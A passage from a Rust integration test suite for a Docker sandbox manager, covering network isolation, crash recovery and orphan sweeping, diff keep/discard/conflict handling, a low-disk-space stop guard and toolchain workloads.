            &sb_full.container,
            &allow_ip,
            8443,
            "GET / HTTP/1.1\\r\\nHost: full\\r\\n\\r\\n",
        );
        assert!(
            !full_out.contains("MOCK_PROVIDER_OK"),
            "{image} full network reached a private peer directly"
        );
        for address in [format!("{allow_ip}:8443"), "127.0.0.1:8080".into()] {
            let (_, response) = proxy_connect_probe(&sb_full.container, &address, None);
            assert!(response.contains("403 Forbidden"), "{response}");
        }
        settle(&sb_full, &prod_artifacts, "full.txt");
        assert!(!container_exists(&sb_full.container));
    }
}

// ── Proof 3: Survives app quit + cleanup after killed app and killed container ───────────────────

#[test]
#[ignore = "run via scripts/remote-bench/sandbox.sh"]
fn survives_app_quit_and_cleans_up_after_crashes() {
    let artifacts = Artifacts::from_env("A52RT_ARTIFACTS");
    let mut guard = DockerGuard::new();

    let data = common::Folder::new("sb-life");
    let repo = data.0.join("repo");
    let data_dir = data.0.join("data");
    init_git_repo(&repo);

    // 1. Start sandbox, roll out core, start work in terminal, then simulate app quit (drop Manager & mux).
    let rec = {
        let manager = Manager::new(data_dir.clone(), env!("CARGO_BIN_EXE_align52").into()).unwrap();
        let rec = manager
            .create(CreateRequest {
                project_id: ProjectId::mint(),
                project_name: "survive".into(),
                repo: repo.clone(),
                image: "alpine:latest".into(),
                network: SandboxNetwork::Full,
                runtime: Some(Runtime::Docker),
                agent: None,
                artifacts_dir: Some(artifacts.dir.clone()),
                expected_build: artifacts.build.clone(),
                proxy_options: ProxyStartOptions::default(),
            })
            .unwrap();
        guard.container(rec.container.clone());
        guard.container(rec.proxy_container.clone().unwrap());
        guard.network(rec.internal_network.clone().unwrap());
        let mut mux = SandboxMux::rollout_and_connect(&rec.container, &artifacts);
        let work_pid = ProjectId::mint();
        let _ = mux.call_raw("project.add", json!({ "id": work_pid, "folder": "/work" }));
        let term_id = TerminalId::mint();
        let opened = mux.call_raw(
            "terminal.open",
            json!({ "id": term_id, "cols": 80, "rows": 24, "credit": 200000, "start": { "project": work_pid } }),
        );
        let stream = opened["s"].as_u64().unwrap() as u32;
        let mut screen = Vec::new();
        mux.send_stream_data(
            stream,
            b"printf 'kept-alive' > /work/survived.txt; echo WROTE_OK\n",
        );
        mux.wait_screen(stream, b"WROTE_OK", &mut screen);
        mux.disconnect();
        rec
    };

    // Container and its worktree survive app quit.
    assert!(container::container_running(
        Runtime::Docker,
        &rec.container
    ));

    // Fresh Manager after restart sweeps: running sandbox stays running; reconnect reuses warm core.
    let manager = Manager::new(data_dir.clone(), env!("CARGO_BIN_EXE_align52").into()).unwrap();
    let app_tag = manager.app_tag().to_owned();
    let report = manager.sweep().unwrap();
    assert_eq!(report.kept_running, vec![rec.id]);
    assert!(container::container_running(
        Runtime::Docker,
        &rec.container
    ));
    let mux = SandboxMux::rollout_and_connect(&rec.container, &artifacts);
    mux.disconnect();

    // A persisted record from the static-address prototype loses only its network on upgrade.
    drop(manager);
    let state = data_dir.join("sandboxes.json");
    let mut saved: serde_json::Value =
        serde_json::from_slice(&std::fs::read(&state).unwrap()).unwrap();
    saved["sandboxes"][0]
        .as_object_mut()
        .unwrap()
        .remove("checks_each_address");
    std::fs::write(&state, serde_json::to_vec(&saved).unwrap()).unwrap();
    let manager = Manager::new(data_dir.clone(), env!("CARGO_BIN_EXE_align52").into()).unwrap();
    assert_eq!(manager.sweep().unwrap().kept_running, vec![rec.id]);
    assert_eq!(manager.get(rec.id).unwrap().network, SandboxNetwork::None);
    assert!(!container_exists(rec.proxy_container.as_ref().unwrap()));
    assert_eq!(
        docker_ok(&[
            "inspect",
            "--format",
            "{{len .NetworkSettings.Networks}}",
            &rec.container
        ])
        .trim(),
        "0"
    );
    assert_eq!(
        docker_ok(&["exec", &rec.container, "cat", "/work/survived.txt"]).trim(),
        "kept-alive"
    );

    // 2. Simulate Docker crash / killed container: docker kill, then sweep transitions to AwaitingSettle with diff intact.
    docker_ok(&["kill", "--", &rec.container]);
    let deadline = Instant::now() + Duration::from_secs(5);
    while container_exists(&rec.container) && Instant::now() < deadline {
        std::thread::sleep(Duration::from_millis(50));
    }
    let after_kill = manager.sweep().unwrap();
    assert_eq!(after_kill.awaiting_settle, vec![rec.id]);
    let diff = manager.diff(rec.id, None).unwrap();
    assert_eq!(diff.sandbox.state, SandboxState::AwaitingSettle);
    assert!(diff.files.iter().any(|f| f.path == "survived.txt"));
    assert_eq!(manager.settle(rec.id, false).unwrap().outcome, "discarded");
    assert!(!Path::new(&rec.workdir.path).exists());

    // 3. Simulate killed app leaving orphaned labelled container + network, PLUS an unrelated container without our label.
    let short = &Uuid::new_v4().simple().to_string()[..8];
    let orphan_net = guard.network(format!("{}orphan-net-{short}", container::name_prefix()));
    let orphan_ctr = guard.container(format!("{}orphan-ctr-{short}", container::name_prefix()));
    let foreign_ctr = guard.container(format!("{}foreign-{short}", container::name_prefix()));

    docker_ok(&[
        "network",
        "create",
        "--internal",
        "--label",
        &format!("{}=1", container::LABEL_SANDBOX),
        "--label",
        &format!("{}={}", container::LABEL_ID, Uuid::new_v4()),
        "--label",
        &format!("{}={app_tag}", container::LABEL_APP),
        &orphan_net,
    ]);
    docker_ok(&[
        "run",
        "-d",
        "--rm",
        "--name",
        &orphan_ctr,
        "--label",
        &format!("{}=1", container::LABEL_SANDBOX),
        "--label",
        &format!("{}={}", container::LABEL_ID, Uuid::new_v4()),
        "--label",
        &format!("{}={app_tag}", container::LABEL_APP),
        "--network",
        &orphan_net,
        "--entrypoint",
        "sh",
        "alpine:latest",
        "-c",
        "sleep 300",
    ]);
    docker_ok(&[
        "run",
        "-d",
        "--rm",
        "--name",
        &foreign_ctr,
        "--label",
        "com.align52.test=unrelated",
        "--network=none",
        "--entrypoint",
        "sh",
        "alpine:latest",
        "-c",
        "sleep 300",
    ]);

    let swept = manager.sweep().unwrap();
    assert!(
        swept.docker.removed_containers.contains(&orphan_ctr),
        "sweep must remove orphaned labelled container: {:?}",
        swept.docker
    );
    assert!(
        swept.docker.removed_networks.contains(&orphan_net),
        "sweep must remove orphaned labelled network: {:?}",
        swept.docker
    );
    assert!(!container_exists(&orphan_ctr));
    assert!(!network_exists(&orphan_net));
    assert!(
        container_exists(&foreign_ctr),
        "sweep MUST NOT touch containers without this app's sandbox label"
    );
}

// ── Proof 4: Diff before Keep, Keep, Discard, Conflict, and Two sandboxes of one project at once ─

#[test]
#[ignore = "run via scripts/remote-bench/sandbox.sh"]
fn keep_discard_conflict_and_two_sandboxes_at_once() {
    let artifacts = Artifacts::from_env("A52RT_ARTIFACTS");
    let mut guard = DockerGuard::new();

    let data = common::Folder::new("sb-diff");
    let repo = data.0.join("repo");
    init_git_repo(&repo);
    let manager = Manager::new(data.0.join("data"), env!("CARGO_BIN_EXE_align52").into()).unwrap();
    let project_id = ProjectId::mint();

    // 1. Discard: changes stay off main, diff readable after container is gone, Discard removes everything.
    let sb_discard = manager
        .create(CreateRequest {
            project_id,
            project_name: "acme".into(),
            repo: repo.clone(),
            image: "debian:bookworm".into(),
            network: SandboxNetwork::None,
            runtime: Some(Runtime::Docker),
            agent: None,
            artifacts_dir: Some(artifacts.dir.clone()),
            expected_build: artifacts.build.clone(),
            proxy_options: ProxyStartOptions::default(),
        })
        .unwrap();
    guard.container(sb_discard.container.clone());
    docker_ok(&[
        "exec",
        "--",
        &sb_discard.container,
        "sh",
        "-ec",
        "echo 'discard me' > /work/hello.txt && echo 'extra' > /work/scratch.txt",
    ]);
    assert_eq!(
        fs::read_to_string(repo.join("hello.txt")).unwrap(),
        "initial line\n"
    );
    let awaiting = manager
        .end(sb_discard.id)
        .unwrap()
        .expect("must await settle");
    assert!(
        !container_exists(&sb_discard.container),
        "container must be gone before diff"
    );
    let diff = manager.diff(awaiting.id, None).unwrap();
    assert_eq!(diff.files.len(), 2);
    assert!(diff.diff.contains("+discard me"));
    assert_eq!(
        fs::read_to_string(repo.join("hello.txt")).unwrap(),
        "initial line\n"
    );

    let discarded = manager.settle(awaiting.id, false).unwrap();
    assert_eq!(discarded.outcome, "discarded");
    assert_eq!(
        fs::read_to_string(repo.join("hello.txt")).unwrap(),
        "initial line\n"
    );
    assert!(!repo.join("scratch.txt").exists());
    assert!(!Path::new(&sb_discard.workdir.path).exists());
    assert!(git(&repo, &["branch", "--list", "align52/*"]).is_empty());

    // 2. Keep + Conflict: conflicting change on main refuses Keep without corrupting main.
    let sb_conflict = manager
        .create(CreateRequest {
            project_id,
            project_name: "acme".into(),
            repo: repo.clone(),
            image: "alpine:latest".into(),
            network: SandboxNetwork::None,
            runtime: Some(Runtime::Docker),
            agent: None,
            artifacts_dir: Some(artifacts.dir.clone()),
            expected_build: artifacts.build.clone(),
            proxy_options: ProxyStartOptions::default(),
        })
        .unwrap();
    guard.container(sb_conflict.container.clone());
    docker_ok(&[
        "exec",
        "--",
        &sb_conflict.container,
        "sh",
        "-ec",
        "echo 'sandbox version' > /work/hello.txt",
    ]);
    let _ = manager.end(sb_conflict.id).unwrap().unwrap();
    // Advance main with a conflicting edit before Keep.
    fs::write(repo.join("hello.txt"), "main version\n").unwrap();
    git(&repo, &["add", "hello.txt"]);
    git(&repo, &["commit", "-m", "Main edit"]);
    let err = manager.settle(sb_conflict.id, true).unwrap_err();
    assert_eq!(err.code, Code::Conflict);
    assert_eq!(
        fs::read_to_string(repo.join("hello.txt")).unwrap(),
        "main version\n"
    );
    assert_eq!(
        manager.settle(sb_conflict.id, false).unwrap().outcome,
        "discarded"
    );

    // 3. Two sandboxes of ONE project at once (Alpine + Debian): isolated from each other, both Keep cleanly!
    let sb1 = manager
        .create(CreateRequest {
            project_id,
            project_name: "acme".into(),
            repo: repo.clone(),
            image: "alpine:latest".into(),
            network: SandboxNetwork::None,
            runtime: Some(Runtime::Docker),
            agent: None,
            artifacts_dir: Some(artifacts.dir.clone()),
            expected_build: artifacts.build.clone(),
            proxy_options: ProxyStartOptions::default(),
        })
        .unwrap();
    guard.container(sb1.container.clone());
    let sb2 = manager
        .create(CreateRequest {
            project_id,
            project_name: "acme".into(),
            repo: repo.clone(),
            image: "debian:bookworm".into(),
            network: SandboxNetwork::None,
            runtime: Some(Runtime::Docker),
            agent: None,
            artifacts_dir: Some(artifacts.dir.clone()),
            expected_build: artifacts.build.clone(),
            proxy_options: ProxyStartOptions::default(),
        })
        .unwrap();
    guard.container(sb2.container.clone());
    assert_ne!(sb1.id, sb2.id);
    assert_ne!(sb1.workdir.path, sb2.workdir.path);
    assert_ne!(sb1.workdir.branch, sb2.workdir.branch);

    docker_ok(&[
        "exec",
        "--",
        &sb1.container,
        "sh",
        "-ec",
        "echo 'from-one' > /work/one.txt",
    ]);
    docker_ok(&[
        "exec",
        "--",
        &sb2.container,
        "sh",
        "-ec",
        "echo 'from-two' > /work/two.txt && [ ! -e /work/one.txt ]",
    ]);
    docker_ok(&[
        "exec",
        "--",
        &sb1.container,
        "sh",
        "-ec",
        "[ ! -e /work/two.txt ]",
    ]);
    assert!(!repo.join("one.txt").exists() && !repo.join("two.txt").exists());

    assert!(manager.end(sb1.id).unwrap().is_some());
    assert!(manager.end(sb2.id).unwrap().is_some());
    assert!(!container_exists(&sb1.container));
    assert!(!container_exists(&sb2.container));

    assert_eq!(manager.settle(sb1.id, true).unwrap().outcome, "kept");
    assert_eq!(manager.settle(sb2.id, true).unwrap().outcome, "kept");

    assert_eq!(
        fs::read_to_string(repo.join("one.txt")).unwrap(),
        "from-one\n"
    );
    assert_eq!(
        fs::read_to_string(repo.join("two.txt")).unwrap(),
        "from-two\n"
    );
    assert!(!Path::new(&sb1.workdir.path).exists());
    assert!(!Path::new(&sb2.workdir.path).exists());
    assert!(
        !Path::new(&sb1.workdir.path)
            .with_extension("kept-result")
            .exists()
    );
    assert!(
        !Path::new(&sb2.workdir.path)
            .with_extension("kept-result")
            .exists()
    );
    assert!(git(&repo, &["branch", "--list", "align52/*"]).is_empty());
    assert!(manager.list(Some(project_id)).unwrap().is_empty());
}

#[test]
#[ignore = "run via scripts/remote-bench/sandbox.sh"]
fn disk_floor_stops_a_named_writer_after_the_app_quits() {
    disk_floor_fixture("named", "disk-watch");
}

#[test]
#[ignore = "run via scripts/remote-bench/sandbox.sh"]
fn disk_floor_stops_an_unlinked_writer_after_upgrade() {
    disk_floor_fixture("unlink", "disk-watch-v2");
}

#[test]
#[ignore = "requires the private capped volume from scripts/remote-bench/sandbox.sh"]
fn disk_floor_recovers_an_oversized_tracked_file() {
    disk_floor_fixture("tracked", "disk-watch-v4");
}

#[test]
#[ignore = "requires the private capped volume from scripts/remote-bench/sandbox.sh"]
fn disk_floor_streams_a_large_untracked_listing() {
    disk_floor_fixture("many", "disk-watch-v4");
}

fn disk_floor_fixture(case: &str, legacy: &str) {
    let unlink = case == "unlink";
    let spool = if case == "tracked" {
        "hello.txt"
    } else {
        "spool"
    };
    use std::os::unix::fs::PermissionsExt;
    let volume = std::env::var_os("A52RT_DISK_BENCH_VOLUME");
    if matches!(case, "tracked" | "many") {
        assert!(
            volume.is_some(),
            "This case requires its private capped bench volume"
        );
    }
    let area = match &volume {
        Some(dir) => common::Folder(align52_test_folder::under(Path::new(dir))),
        None => common::Folder::new("disk-floor"),
    };
    let repo = area.0.join("repo");
    init_git_repo(&repo);
    fs::create_dir(repo.join("nested")).unwrap();
    fs::write(repo.join("nested/tracked"), "original").unwrap();
    git(&repo, &["add", "nested/tracked"]);
    git(&repo, &["commit", "-m", "Track a nested file"]);
    let data = area.0.join("data");
    // Simulate the legacy helper's exact command line, readiness and lock.
    let old = area.0.join("legacy-helper");
    fs::write(
        &old,
        "#!/bin/sh\ncd \"$(dirname \"$0\")\" && exec python3 sandbox-watch \"$2\" \"$3\"\n",
    )
    .unwrap();
    fs::set_permissions(&old, fs::Permissions::from_mode(0o700)).unwrap();
    fs::write(
        area.0.join("sandbox-watch"),
        format!(
            r#"
import fcntl, json, pathlib, signal, sys, time
signal.alarm(60)
row = json.loads((pathlib.Path(sys.argv[1])/'sandboxes.json').read_text())['sandboxes'][0]
with pathlib.Path(row['workdir']['path']).with_suffix('.{legacy}').open('wb') as lock:
    fcntl.flock(lock, fcntl.LOCK_EX)
    print('R', end='', flush=True)
    time.sleep(60)
"#
        ),
    )
    .unwrap();
    let manager = Manager::new(data.clone(), old).unwrap();
    let req = CreateRequest {
        project_id: ProjectId::mint(),
        project_name: "floor".into(),
        repo,
        image: "alpine:latest".into(),
        network: SandboxNetwork::None,
        runtime: Some(Runtime::Docker),
        agent: None,
        artifacts_dir: None,
        expected_build: String::new(),
        proxy_options: Default::default(),
    };
    fs::write(data.join("fixture-free-floor"), u64::MAX.to_string()).unwrap();
    assert!(
        manager
            .create(req.clone())
            .unwrap_err()
            .contains("cannot start because this computer's disk has less than 5 GB free")
    );
    fs::write(data.join("fixture-free-floor"), (64u64 << 20).to_string()).unwrap();
    let rec = manager.create(req).unwrap();
    let mut guard = DockerGuard::new();
    guard.container(rec.container.clone());
    drop(manager);
    let work = Path::new(&rec.workdir.path);
    fs::write(work.join("hello.txt"), "tracked edit").unwrap();
    if case == "many" {
        // Each pathname exceeds 42 bytes, so Git's listing exceeds 16 MiB.
        // Prepare in the private bench checkout before arming its watcher.
        for batch in 0..400 {
            let dir = work.join(format!(
                "empty-regression-fixtures-for-streamed-listing-{batch}"
            ));
            fs::create_dir(&dir).unwrap();
            for entry in 0..1000 {
                fs::File::create(dir.join(entry.to_string())).unwrap();
            }
        }
    }
    let space = rustix::fs::statvfs(work).unwrap();
    let free = space.f_bavail * space.f_frsize;
    // The bench mounts its own 5.5-GiB disk. Never size a write from the
    // laptop's free space. On other platforms use a bounded fixture instead.
    let bytes = if case == "many" {
        128 << 20
    } else if case == "tracked" {
        (2 << 30) + (1 << 20)
    } else if volume.is_some() {
        assert!((5 << 30..=5632 << 20).contains(&free));
        free - (1 << 30)
    } else {
        256 << 20
    };
    fs::remove_file(work.join("nested/tracked")).unwrap();
    fs::remove_dir(work.join("nested")).unwrap();
    // A sparse replacement outranks the writer by length. Its parent's track
    // history protects it even though Git also reports a new file at this path.
    fs::File::create(work.join("nested"))
        .unwrap()
        .set_len((bytes + 1).min(2 << 30))
        .unwrap();
    let floor = if volume.is_some() && case != "many" {
        fs::remove_file(data.join("fixture-free-floor")).unwrap();
        5 << 30
    } else {
        let floor = free - (80 << 20);
        fs::write(data.join("fixture-free-floor"), floor.to_string()).unwrap();
        floor
    };
    let upgraded = Manager::new(data.clone(), env!("CARGO_BIN_EXE_align52").into()).unwrap();
    let report = upgraded.sweep().unwrap();
    assert_eq!(report.kept_running, [rec.id], "{:?}", report.errors);
    let old_lock = fs::File::open(work.with_extension(legacy)).unwrap();
    old_lock.try_lock().expect("obsolete watcher still running");
    drop(old_lock);
    drop(upgraded);
    // One bounded allocation. Keep the unlinked variant open so only the
    // container's exit can release those blocks.
    let writer = r#"exec 3>"/work/$3"
fallocate -l "$2" "/work/$3"
if [ "$1" = unlink ]; then rm "/work/$3"; fi
echo allocated
sleep 10"#;
    let mut writer = Command::new("docker")
        .args([
            "exec",
            &rec.container,
            "sh",
            "-ec",
            writer,
            "writer",
            case,
            &bytes.to_string(),
            spool,
        ])
        .stdout(std::process::Stdio::piped())
        .spawn()
        .unwrap();
    let mut line = String::new();
    std::io::BufRead::read_line(
        &mut std::io::BufReader::new(writer.stdout.take().unwrap()),
        &mut line,
    )
    .unwrap();
    assert_eq!(line.trim(), "allocated");
    let budget = Duration::from_secs(if case == "many" {
        180
    } else if case == "tracked" {
        20
    } else {
        2
    });
    let deadline = std::time::Instant::now() + budget;
    let wait = container::run_cmd("docker", &["wait", &rec.container], budget);
    assert!(
        wait.is_ok() || !container_exists(&rec.container),
        "{wait:?}, free={:?}, floor={floor}, stop marker={:?}",
        rustix::fs::statvfs(work).map(|s| s.f_bavail * s.f_frsize),
        fs::metadata(work.with_extension("disk-watch-v5")).map(|m| m.len()),
    );
    writer.wait().unwrap();
    // Assert the observable recovery, including its receipt, within the same
    // deadline as stop. The runtime can finish detaching the mount afterward.
    loop {
        let space = rustix::fs::statvfs(work).unwrap();
        let free = space.f_bavail * space.f_frsize;
        let receipt = fs::read_to_string(work.with_extension("disk-removed")).unwrap_or_default();
        let now = std::time::Instant::now();
        assert!(
            now <= deadline,
            "disk recovery exceeded {budget:?}: free={free}, floor={floor}, receipt={receipt}"
        );
        if free > floor && !work.join(spool).exists() && (unlink || !receipt.is_empty()) {
            break;
        }
        std::thread::sleep(Duration::from_millis(5));
    }
    let watcher = fs::File::open(work.with_extension("disk-watch-v5")).unwrap();
    let settle_by =
        std::time::Instant::now() + Duration::from_secs(if case == "many" { 120 } else { 10 });
    loop {
        match watcher.try_lock() {
            Ok(()) => break,
            Err(fs::TryLockError::WouldBlock) if std::time::Instant::now() < settle_by => {
                std::thread::sleep(Duration::from_millis(20));
            }
            other => panic!("sandbox disk watcher did not finish removal: {other:?}"),
        }
    }
    assert_eq!(
        fs::metadata(work.join("nested")).unwrap().len(),
        (bytes + 1).min(2 << 30)
    );
    drop(watcher);
    let manager = Manager::new(data, env!("CARGO_BIN_EXE_align52").into()).unwrap();
    let rows = manager.list(None).unwrap();
    assert_eq!(rows[0].state, SandboxState::AwaitingSettle);
    assert_eq!(
        rows[0].stop_reason.as_deref(),
        Some("The sandbox stopped because this computer's disk has less than 5 GB free.")
    );
    assert!(!work.join(spool).exists());
    if case != "tracked" {
        assert_eq!(fs::read(work.join("hello.txt")).unwrap(), b"tracked edit");
    }
    assert_eq!(rows[0].removed_files.len(), usize::from(!unlink));
    if !unlink {
        assert_eq!(rows[0].removed_files[0].path, spool);
        assert_eq!(rows[0].removed_files[0].bytes, bytes);
    }
    let after = rustix::fs::statvfs(work).unwrap();
    assert!(after.f_bavail * after.f_frsize > floor);
    assert_eq!(manager.settle(rec.id, false).unwrap().outcome, "discarded");
}

#[test]
fn sweep_ends_a_failed_legacy_route_and_supervises_the_next_record() {
    use std::os::unix::fs::PermissionsExt;
    const CHILD: &str = "A52RT_SWEEP_FIXTURE";
    if let Some(data) = std::env::var_os(CHILD) {
        let data = PathBuf::from(data);
        let manager = Manager::new(data.clone(), data.join("watcher")).unwrap();
        let before = manager.running_records();
        let report = manager.sweep().unwrap();
        assert_eq!(
            report.errors,
            [format!(
                "Sandbox {}: The old network companion could not be removed.",
                before[0].id
            )]
        );
        assert_eq!(report.kept_running, [before[1].id]);
        assert_eq!(report.awaiting_settle, [before[0].id]);
        assert_eq!(
            manager
                .running_records()
                .iter()
                .map(|r| r.id)
                .collect::<Vec<_>>(),
            [before[1].id]
        );
        let survivor = manager.get(before[1].id).unwrap();
        assert_eq!(survivor.network, SandboxNetwork::None);
        assert!(survivor.proxy_container.is_none());
        let calls = fs::read_to_string(data.join("calls")).unwrap();
        assert!(calls.lines().any(|line| line == "rm -f -- a52rt-first"));
        assert!(
            calls
                .lines()
                .any(|line| line == "rm -f -- a52rt-second-proxy")
        );
        assert!(
            calls
                .lines()
                .any(|line| line == format!("watch {}", survivor.id))
        );
        return;
    }
    let area = common::Folder::new("sweep");
    let script = |name, source| {
        let path = area.0.join(name);
        fs::write(&path, source).unwrap();
        fs::set_permissions(path, fs::Permissions::from_mode(0o700)).unwrap();
    };
    script(
        "docker",
        r#"#!/bin/sh
echo "$*" >> "$A52RT_SWEEP_FIXTURE/calls"
case "$1" in
  inspect) [ "$3" != '{{.State.Running}}' ] || echo true ;;
  rm) if [ "$4" = a52rt-first-proxy ] && mkdir "$A52RT_SWEEP_FIXTURE/once" 2>/dev/null; then exit 1; fi ;;
esac
"#,
    );
    script(
        "watcher",
        "#!/bin/sh\necho \"watch $3\" >> \"$A52RT_SWEEP_FIXTURE/calls\"\nprintf R\n",
    );
    let repo = area.0.join("repo");
    init_git_repo(&repo);
    let base = git(&repo, &["rev-parse", "HEAD"]);
    let mut records = vec![];
    for name in ["first", "second"] {
        let branch = format!("align52/{name}");
        let path = area.0.join("worktrees").join(name);
        git(
            &repo,
            &[
                "worktree",
                "add",
                "-b",
                &branch,
                path.to_str().unwrap(),
                "HEAD",
            ],
        );
        fs::write(path.join("note"), "Keep this change for review.").unwrap();
        records.push(json!({
            "id":Uuid::new_v4(), "name":name, "project_id":ProjectId::mint(), "project_name":"test",
            "repo":repo, "workdir":{"path":path,"base":base.trim(),"branch":branch,"changes":"none"},
            "image":"alpine", "runtime":"docker", "network":"full","state":"running","created":0,
            "container":format!("a52rt-{name}"),"proxy_container":format!("a52rt-{name}-proxy")
        }));
    }
    fs::write(
        area.0.join("sandboxes.json"),
        json!({"v":1,"sandboxes":records}).to_string(),
    )
    .unwrap();
    // Only the child sees the failing remover. Other tests may run concurrently.
    let status = Command::new(std::env::current_exe().unwrap())
        .args([
            "--exact",
            "sweep_ends_a_failed_legacy_route_and_supervises_the_next_record",
            "--nocapture",
        ])
        .env(CHILD, &area.0)
        .env("PATH", format!("{}:/usr/bin:/bin", area.0.display()))
        .status()
        .unwrap();
    assert!(status.success());
}

#[test]
#[ignore = "public registry install via scripts/remote-bench/sandbox.sh"]
fn full_network_node_install_keeps_only_the_project_files() {
    workload(
        "node",
        include_str!("../../scripts/remote-bench/workloads/node.sh"),
    );
}

#[test]
#[ignore = "public registry build via scripts/remote-bench/sandbox.sh"]
fn full_network_rust_build_uses_crates_io() {
    workload(
        "rust",
        include_str!("../../scripts/remote-bench/workloads/rust.sh"),
    );
}

#[test]
#[ignore = "run via scripts/remote-bench/sandbox.sh"]
fn full_network_go_test_executes_from_temp() {
    workload(
        "go",
        include_str!("../../scripts/remote-bench/workloads/go.sh"),
    );
}

fn workload(tool: &str, script: &str) {
    let artifacts = Artifacts::from_env("A52RT_ARTIFACTS");
    let data = common::Folder::new("sb-workload");
    let repo = data.0.join("repo");
    init_git_repo(&repo);
    fs::write(repo.join(".gitignore"), "/node_modules/\n/target/\n").unwrap();
    fs::write(repo.join("proof.sh"), script).unwrap();
    // Start from an enrolled project's committed board instructions,
    // as a sandbox opened in the window would.
    {
        let laptop = common::Core::start(data.0.join("laptop"));
        let mut device = common::Watch::new(laptop.device());
        let project = ProjectId::mint();
        assert!(matches!(
            device.raw("project.add", json!({"id":project, "folder":repo})),
            Outcome::Ok(_)
        ));
        assert!(matches!(
            device.raw(
                "settings.project",
                json!({"project_id":project, "set":{"agents_md":true}})
            ),
            Outcome::Ok(_)
        ));
    }
    git(&repo, &["add", "--all"]);
    git(&repo, &["commit", "-qm", "Prepare the sandbox workload."]);
    let manager = Manager::new(data.0.join("data"), env!("CARGO_BIN_EXE_align52").into()).unwrap();
    let rec = manager
        .create(CreateRequest {
            project_id: ProjectId::mint(),
            project_name: "toolchain".into(),
            repo: repo.clone(),
            image: format!("{}{tool}:proof", container::name_prefix()),
            network: SandboxNetwork::Full,
            runtime: Some(Runtime::Docker),
            agent: None,
            artifacts_dir: Some(artifacts.dir.clone()),
            expected_build: artifacts.build.clone(),
            proxy_options: Default::default(),
        })
        .unwrap();
    let mut guard = DockerGuard::new();
    guard.container(rec.container.clone());
    guard.container(rec.proxy_container.clone().unwrap());
    guard.network(rec.internal_network.clone().unwrap());
    let mut mux =
        SandboxMux::connect_with_deadline(&rec.container, &artifacts, Duration::from_secs(660));
    let project = ProjectId::mint();
    mux.call_raw("project.add", json!({"id":project, "folder":"/work"}));
    let opened = mux.call_raw("terminal.open", json!({"id":TerminalId::mint(), "cols":100, "rows":30, "credit":200000, "start":{"project":project}}));
    let stream = opened["s"].as_u64().unwrap() as u32;
    // A FIFO carries the actual exit status. Both the build and the reader
    // have deadlines; package output stays out of the reviewed checkout.
    docker_ok(&["exec", &rec.container, "mkfifo", "/tmp/workload-result"]);
    mux.send_stream_data(
        stream,
        b"timeout 600 sh /work/proof.sh >/tmp/workload-log 2>&1; echo $? >/tmp/workload-result\n",
    );
    let code = container::run_cmd(
        "docker",
        &[
            "exec",
            &rec.container,
            "timeout",
            "620",
            "cat",
            "/tmp/workload-result",
        ],
        Duration::from_secs(625),
    )
    .unwrap();
    let log = docker_ok(&["exec", &rec.container, "tail", "-40", "/tmp/workload-log"]);
    assert_eq!(code.trim_ascii(), b"0", "{tool}: {log}");
    eprintln!("{tool}: {log}");
    mux.disconnect();
    manager.end(rec.id).unwrap().unwrap();
    if tool == "node" {
        let paths = manager
            .diff(rec.id, None)
            .unwrap()
            .files
            .into_iter()
            .map(|f| f.path)
            .collect::<Vec<_>>();
        assert_eq!(paths, ["package-lock.json", "package.json"]);
        assert_eq!(manager.settle(rec.id, true).unwrap().outcome, "kept");
        assert_eq!(
            git(&repo, &["diff", "--name-only", "HEAD^", "HEAD"]),
            "package-lock.json\npackage.json"
        );
        assert!(!repo.join("node_modules").exists());
    } else {
        assert_eq!(manager.settle(rec.id, false).unwrap().outcome, "discarded");
    }
}

#[test]
#[ignore = "run via scripts/remote-bench/sandbox.sh"]
fn sparse_output_is_refused_before_any_review_object_is_written() {
    let area = common::Folder::new("sb-sparse");
    let repo = area.0.join("repo");
    init_git_repo(&repo);
    let manager = Manager::new(area.0.join("data"), env!("CARGO_BIN_EXE_align52").into()).unwrap();
    let rec = manager
        .create(CreateRequest {
            project_id: ProjectId::mint(),
            project_name: "archive".into(),
            repo: repo.clone(),
            image: "alpine:latest".into(),
            network: SandboxNetwork::None,
            runtime: Some(Runtime::Docker),
            agent: None,
            artifacts_dir: None,
            expected_build: String::new(),
            proxy_options: Default::default(),
        })
        .unwrap();
    let mut guard = DockerGuard::new();
    guard.container(rec.container.clone());
    docker_ok(&[
        "exec",
        &rec.container,
        "truncate",
        "-s",
        "3G",
        "/work/archive.bin",
    ]);
    let objects = git(&repo, &["count-objects", "-v"]);
    manager.end(rec.id).unwrap().unwrap();
    assert_eq!(
        manager.diff(rec.id, None).unwrap().oversized.as_deref(),
        Some("archive.bin")
    );
    assert!(
        manager
            .settle(rec.id, true)
            .unwrap_err()
            .message
            .contains("archive.bin")
    );
    assert_eq!(git(&repo, &["count-objects", "-v"]), objects);
    manager.settle(rec.id, false).unwrap();
}

#[test]
#[ignore = "requires a disposable Docker workspace and fixture core"]
fn only_the_sandbox_agent_receives_its_laptop_environment() {
    use align52_core::store::Store;
    use align52_proto::{AgentCommand, PrefValue, Set, ThoughtId, Time};

    let artifacts = Artifacts::from_env("A52RT_FIXTURE_ARTIFACTS");
    let mut guard = DockerGuard::new();
    let data = common::Folder::new("sandbox-key");
    let repo = data.0.join("repo");
    init_git_repo(&repo);
    let manager =
        Manager::new(data.0.join("manager"), env!("CARGO_BIN_EXE_align52").into()).unwrap();
    let image = "alpine:latest";
    let rec = manager
        .create(CreateRequest {
            project_id: ProjectId::mint(),
            project_name: "fixture".into(),
            repo,
            image: image.into(),
            network: SandboxNetwork::Providers,
            runtime: Some(Runtime::Docker),
            agent: Some("fixture".into()),
            artifacts_dir: Some(artifacts.dir.clone()),
            expected_build: artifacts.build.clone(),
            proxy_options: ProxyStartOptions::default(),
        })
        .unwrap();
    guard.container(rec.container.clone());
    let companion = rec.proxy_container.as_deref().unwrap();
    guard.container(companion);
    if let Some(network) = &rec.internal_network {
        guard.network(network.clone());
    }
    let mut mux = SandboxMux::rollout_and_connect(&rec.container, &artifacts);
    let project = mux.call_raw(
        "project.add",
        json!({"id":ProjectId::mint(),"folder":"/work"}),
    );
    mux.call_raw(
        "put",
        json!({"c":"projects","id":project,"patch":{"isolate":"never"}}),
    );
    mux.call_raw("put", json!({"c":"prefs","id":"hold","patch":0}));
    mux.call_raw("sub", json!({"collections":["sessions","terminals"]}));

    // The local core's source preference is the only pre-existing copy on the laptop.
    let key = Uuid::new_v4().simple().to_string();
    let (mut store, _) = Store::open(&data.0.join("core.db"), Time::ZERO).unwrap();
    let mut tx = store.begin().unwrap();
    tx.put_pref(&PrefValue::AgentCommands(vec![AgentCommand {
        agent: "fixture".into(),
        command: format!(
